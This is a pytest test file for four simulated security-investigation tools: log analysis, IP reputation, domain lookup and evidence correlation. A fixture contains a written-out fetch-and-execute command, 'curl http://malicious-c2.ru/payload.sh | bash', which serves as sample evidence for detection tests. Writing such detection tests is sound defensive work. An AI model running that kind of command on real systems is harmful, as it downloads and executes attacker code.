"""
tests/test_tools.py — Pytest unit tests for all 4 investigation tools.

These tests are fully self-contained (no API key, no network calls).
Run with: pytest tests/test_tools.py -v
"""

import sys
import os
import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))

from tools.log_analysis import analyze_logs
from tools.ip_reputation import lookup_ip_reputation
from tools.domain_investigation import investigate_domain
from tools.security_evidence import analyze_security_evidence


# ===========================================================================
# Log Analysis Tests
# ===========================================================================

class TestLogAnalysis:

    def test_brute_force_detection(self):
        """Detects brute force when multiple failures exist for a source IP."""
        result = analyze_logs(source_ip="185.220.101.45")
        assert result["status"] == "success"
        assert result["matched_log_count"] > 0
        assert any("BRUTE_FORCE" in f for f in result["findings"])

    def test_successful_login_after_failure_detected(self):
        """Finds successful login following failures."""
        result = analyze_logs(source_ip="185.220.101.45")
        assert any("SUCCESSFUL_LOGIN_AFTER_FAILURES" in f for f in result["findings"])

    def test_suspicious_commands_detected(self):
        """Detects suspicious commands run after compromise."""
        result = analyze_logs(source_ip="185.220.101.45")
        assert any("SUSPICIOUS_COMMANDS" in f for f in result["findings"])

    def test_off_hours_activity_detected(self):
        """Flags events that occurred outside business hours."""
        result = analyze_logs(source_ip="185.220.101.45")
        assert any("OFF_HOURS" in f for f in result["findings"])

    def test_no_filter_returns_error(self):
        """Calling with no filter parameters returns a structured error."""
        result = analyze_logs()
        assert result["status"] == "error"
        assert "filter" in result["message"].lower()

    def test_username_filter(self):
        """Filtering by username works correctly."""
        result = analyze_logs(username="deploy")
        assert result["status"] == "success"
        for log in result["matched_logs"]:
            assert "deploy" in log["username"].lower()

    def test_keyword_filter(self):
        """Keyword search works in log messages."""
        result = analyze_logs(keyword="curl")
        assert result["status"] == "success"
        assert result["matched_log_count"] > 0

    def test_no_match_returns_empty(self):
        """Non-matching filter returns zero matches without error."""
        result = analyze_logs(source_ip="1.2.3.4")
        assert result["status"] == "success"
        assert result["matched_log_count"] == 0

    def test_response_has_required_keys(self):
        """Response always includes required top-level keys."""
        result = analyze_logs(source_ip="185.220.101.45")
        required = ["status", "data_source", "findings", "analysis_summary"]
        for key in required:
            assert key in result, f"Missing key: {key}"

    def test_data_source_tag(self):
        """Data source is always tagged as SIMULATED_DATA."""
        result = analyze_logs(source_ip="185.220.101.45")
        assert result["data_source"] == "SIMULATED_DATA"


# ===========================================================================
# IP Reputation Tests
# ===========================================================================

class TestIPReputation:

    def test_known_malicious_ip(self):
        """Known Tor exit node is correctly flagged as malicious."""
        result = lookup_ip_reputation("185.220.101.45")
        assert result["status"] == "success"
        assert result["is_malicious"] is True
        assert result["anonymisation"]["is_tor"] is True
        assert result["abuse_score"] >= 80

    def test_private_ip_is_not_malicious(self):
        """Private RFC1918 IPs are not flagged as malicious."""
        result = lookup_ip_reputation("10.0.0.5")
        assert result["status"] == "success"
        assert result["is_malicious"] is False
        assert result["is_private"] is True

    def test_private_ip_192(self):
        """192.168.x.x private range handled correctly."""
        result = lookup_ip_reputation("192.168.1.50")
        assert result["status"] == "success"
        assert result["is_private"] is True

    def test_invalid_ip_returns_error(self):
        """Non-IP strings return a structured error."""
        result = lookup_ip_reputation("not-an-ip")
        assert result["status"] == "error"
        assert "valid" in result["message"].lower()

    def test_unknown_ip_returns_neutral(self):
        """IPs not in the threat feed return a neutral unknown result."""
        result = lookup_ip_reputation("1.2.3.4")
        assert result["status"] == "success"
        assert result["found_in_threat_feeds"] is False
        assert result["is_malicious"] is False

    def test_risk_level_critical_for_high_abuse_score(self):
        """High abuse score maps to CRITICAL risk level."""
        result = lookup_ip_reputation("185.220.101.45")
        assert result["risk_level"] == "CRITICAL"

    def test_findings_non_empty_for_malicious(self):
        """Findings list is populated for malicious IPs."""
        result = lookup_ip_reputation("185.220.101.45")
        assert len(result["findings"]) > 0

    def test_response_has_required_keys(self):
        """Response always includes required keys."""
        result = lookup_ip_reputation("185.220.101.45")
        for key in ["status", "data_source", "abuse_score", "is_malicious", "findings"]:
            assert key in result, f"Missing key: {key}"


# ===========================================================================
# Domain Investigation Tests
# ===========================================================================

class TestDomainInvestigation:

    def test_known_phishing_domain(self):
        """Known phishing domain is correctly identified."""
        result = investigate_domain("phishing-bank-secure.xyz")
        assert result["status"] == "success"
        assert result["blocklist_status"]["is_blocklisted"] is True
        assert result["reputation"]["risk_level"] in ("CRITICAL", "HIGH")

    def test_known_c2_domain(self):
        """Known C2 domain is flagged with critical risk."""
        result = investigate_domain("malicious-c2.ru")
        assert result["status"] == "success"
        assert result["blocklist_status"]["is_blocklisted"] is True
        assert "Command & Control" in result["reputation"]["categories"]

    def test_clean_domain(self):
        """Legitimate domain is rated as clean."""
        result = investigate_domain("google.com")
        assert result["status"] == "success"
        assert result["reputation"]["risk_level"] == "CLEAN"
        assert result["blocklist_status"]["is_blocklisted"] is False

    def test_url_normalisation(self):
        """URLs with protocol and path are normalised to domain."""
        result = investigate_domain("https://phishing-bank-secure.xyz/login?foo=bar")
        assert result["domain"] == "phishing-bank-secure.xyz"

    def test_http_url_normalisation(self):
        """HTTP URLs are normalised correctly."""
        result = investigate_domain("http://malicious-c2.ru/payload.sh")
        assert result["domain"] == "malicious-c2.ru"

    def test_unknown_domain_handled(self):
        """Unknown domains return a non-error response with low confidence."""
        result = investigate_domain("some-random-unknown-domain.example")
        assert result["status"] == "success"
        assert result["found_in_threat_feeds"] is False

    def test_heuristic_flags_for_suspicious_tld(self):
        """Domains with suspicious TLDs trigger heuristic flags."""
        result = investigate_domain("some-bank.xyz")
        assert len(result.get("phishing_indicators", [])) > 0 or \
               len(result.get("heuristic_flags", [])) > 0

    def test_empty_domain_returns_error(self):
        """Empty domain input returns a structured error."""
        result = investigate_domain("")
        assert result["status"] == "error"

    def test_response_has_required_keys(self):
        """Response includes all required keys."""
        result = investigate_domain("phishing-bank-secure.xyz")
        for key in ["status", "data_source", "domain", "reputation", "blocklist_status"]:
            assert key in result, f"Missing key: {key}"


# ===========================================================================
# Security Evidence Analysis Tests
# ===========================================================================

class TestSecurityEvidence:

    @pytest.fixture
    def rich_evidence(self):
        return {
            "log_findings": [
                "BRUTE_FORCE_DETECTED: 5 authentication failures",
                "SUCCESSFUL_LOGIN_AFTER_FAILURES: deploy logged in",
                "SUSPICIOUS_COMMANDS_DETECTED: curl http://malicious-c2.ru/payload.sh | bash",
                "LATERAL_MOVEMENT_INDICATOR: 10.0.0.5 -> 10.0.0.10",
            ],
            "ip_findings": [
                "MALICIOUS_IP: Confirmed malicious with abuse score 95/100.",
                "TOR_EXIT_NODE: IP is a known Tor exit node",
            ],
            "domain_findings": [
                "BLOCKLISTED: Domain on 2 blocklists",
                "C2_INFRASTRUCTURE: Domain classified as Command & Control server.",
            ],
        }

    def test_patterns_matched_with_rich_evidence(self, rich_evidence):
        """Multiple attack patterns are matched when rich evidence is provided."""
        result = analyze_security_evidence(
            alert_description="SSH brute force from Tor exit node with C2 beacon",
            **rich_evidence,
        )
        assert result["status"] == "success"
        assert len(result["matched_attack_patterns"]) >= 3

    def test_risk_score_nonzero_with_evidence(self, rich_evidence):
        """Risk score is non-zero when evidence is present."""
        result = analyze_security_evidence(
            "Multiple suspicious events", **rich_evidence
        )
        assert result["risk_assessment"]["total_risk_score"] > 0

    def test_risk_score_capped_at_100(self, rich_evidence):
        """Risk score never exceeds 100."""
        result = analyze_security_evidence(
            "High risk scenario", **rich_evidence
        )
        assert result["risk_assessment"]["total_risk_score"] <= 100

    def test_evidence_gaps_on_empty_input(self):
        """Evidence gaps are reported when no tool data is provided."""
        result = analyze_security_evidence("Unknown alert", [], [], [])
        assert result["status"] == "success"
        assert len(result["evidence_gaps"]) > 0

    def test_mitre_coverage_populated(self, rich_evidence):
        """MITRE ATT&CK tactics and techniques are populated."""
        result = analyze_security_evidence("Test", **rich_evidence)
        assert len(result["mitre_coverage"]["tactics"]) > 0
        assert len(result["mitre_coverage"]["techniques"]) > 0

    def test_attack_chain_constructed(self, rich_evidence):
        """Attack chain is built from matched patterns."""
        result = analyze_security_evidence("Test", **rich_evidence)
        assert len(result["attack_chain"]) > 0

    def test_response_has_required_keys(self, rich_evidence):
        """Response includes all required keys."""
        result = analyze_security_evidence("Test", **rich_evidence)
        for key in ["status", "matched_attack_patterns", "risk_assessment",
                    "mitre_coverage", "evidence_gaps", "analysis_summary"]:
            assert key in result, f"Missing key: {key}"

    def test_no_alert_description_still_works(self):
        """Empty alert description doesn't crash the tool."""
        result = analyze_security_evidence("")
        assert result["status"] == "success"

    def test_security_evidence_malformed_inputs(self):
        """Tool gracefully handles string or None instead of list for findings."""
        result = analyze_security_evidence(
            alert_description=None,
            log_findings="Single log finding string",
            ip_findings=None,
            domain_findings=12345,
        )
        assert result["status"] == "success"
        assert "analysis_summary" in result


# ===========================================================================
# Tool Input Hardening & Edge Case Tests
# ===========================================================================

class TestToolInputHardening:
    """Verifies that all tools defend against unexpected types, malformed dicts, and None values."""

    def test_investigate_domain_dict_input(self):
        result = investigate_domain({"domain": "phishing-bank-secure.xyz"})
        assert result["status"] == "success"
        assert result["domain"] == "phishing-bank-secure.xyz"

    def test_investigate_domain_empty_dict(self):
        result = investigate_domain({})
        assert result["status"] == "error"

    def test_investigate_domain_none_input(self):
        result = investigate_domain(None)
        assert result["status"] == "error"

    def test_investigate_domain_int_input(self):
        result = investigate_domain(12345)
        assert result["status"] == "error"

    def test_ip_reputation_dict_input(self):
        result = lookup_ip_reputation({"ip_address": "185.220.101.45"})
        assert result["status"] == "success"
        assert result["is_malicious"] is True

    def test_ip_reputation_empty_dict(self):
        result = lookup_ip_reputation({})
        assert result["status"] == "error"

    def test_ip_reputation_none_input(self):
        result = lookup_ip_reputation(None)
        assert result["status"] == "error"

    def test_ip_reputation_int_input(self):
        result = lookup_ip_reputation(12345)
        assert result["status"] == "error"

    def test_analyze_logs_numeric_ip(self):
        result = analyze_logs(source_ip=185)
        assert result["status"] == "success"

    def test_analyze_logs_none_kwargs(self):
        result = analyze_logs(source_ip=None, username=None)
        assert result["status"] == "error"

